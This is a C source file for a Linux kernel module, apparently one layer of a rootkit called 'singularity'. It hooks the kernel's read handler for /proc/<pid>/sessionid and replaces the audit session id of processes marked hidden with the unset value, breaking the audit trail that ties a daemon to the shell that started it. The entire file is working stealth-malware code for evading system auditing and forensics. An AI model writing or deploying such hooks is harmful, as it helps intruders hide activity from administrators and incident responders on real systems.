// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 6: /proc/<pid>/sessionid.  The audit session id groups a daemon with
 * the shell that launched it.  Report the unset value for hidden processes.
 */

#include <linux/kernel.h>
#include <linux/fs.h>
#include <linux/string.h>
#include "singularity_core.h"

static ssize_t (*orig_sessionid_read)(struct file *file, char __user *buf,
				      size_t count, loff_t *ppos);

static ssize_t sg_sessionid_read(struct file *file, char __user *buf,
				 size_t count, loff_t *ppos)
{
	ssize_t rc;
	pid_t tgid;

	if (!orig_sessionid_read)
		return -EINVAL;

	rc = orig_sessionid_read(file, buf, count, ppos);
	if (rc <= 0)
		return rc;

	tgid = sg_pid_from_proc_file(file);
	if (!sg_gate_entry(tgid, current->tgid, HK_FLAG_SESSIONID))
		return rc;

	rc = sg_user_set(buf, rc, "4294967295\n");
	sg_forensic_log(current->pid, "proc_sessionid", "spoofed_sessionid", 0);
	return rc;
}

int l6_sessionid_install(void)
{
	if (!g_syms.sessionid_fops || !g_syms.sessionid_fops->read)
		return -ENOENT;

	return sg_install_hook("l6_sessionid", SG_HOOK_FNPTR,
			       &g_syms.sessionid_fops->read, sg_sessionid_read,
			       (void **)&orig_sessionid_read);
}

void l6_sessionid_uninstall(void)
{
	sg_uninstall_hook("l6_sessionid");
}
